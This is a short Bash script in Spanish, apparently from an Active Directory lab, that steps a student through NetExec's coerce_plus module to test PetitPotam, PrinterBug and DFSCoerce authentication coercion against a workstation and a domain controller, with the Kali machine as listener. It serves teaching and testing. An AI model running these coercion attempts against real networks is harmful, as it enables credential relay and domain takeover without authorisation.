#!/usr/bin/env bash
# enumerate.sh  (Kali) -- que metodos de coercion responden WS02 y DC01.
# Uso: ./enumerate.sh <tu_nombre>1 '<pass>' <IP_WS02> <IP_KALI>
U="${1:?usuario}"; P="${2:?contrasena}"; WS02="${3:?IP de WS02}"; KALI="${4:?IP de Kali}"
# --- comun a los scripts de Kali: ensena cada comando y pide Intro antes de ejecutarlo ---
paso() {  # paso <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    \$ $3"
  read -rp "    Intro para ejecutarlo, s para saltarlo, Ctrl+C para salir: " r
  [ "$r" = "s" ] || eval "$3"
}
otra_terminal() {  # otra_terminal <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    En OTRA terminal, y dejalo corriendo:"; echo "    \$ $3"
  read -rp "    Intro cuando este escuchando: " _
}
paso 1 "WS02: NetExec prueba PetitPotam, PrinterBug, DFSCoerce... (VULNERABLE = responde)" \
  "nxc smb $WS02 -u '$U' -p '$P' -M coerce_plus -o LISTENER=$KALI"
paso 2 "DC01: lo mismo" \
  "nxc smb 10.0.2.5 -u '$U' -p '$P' -M coerce_plus -o LISTENER=$KALI"
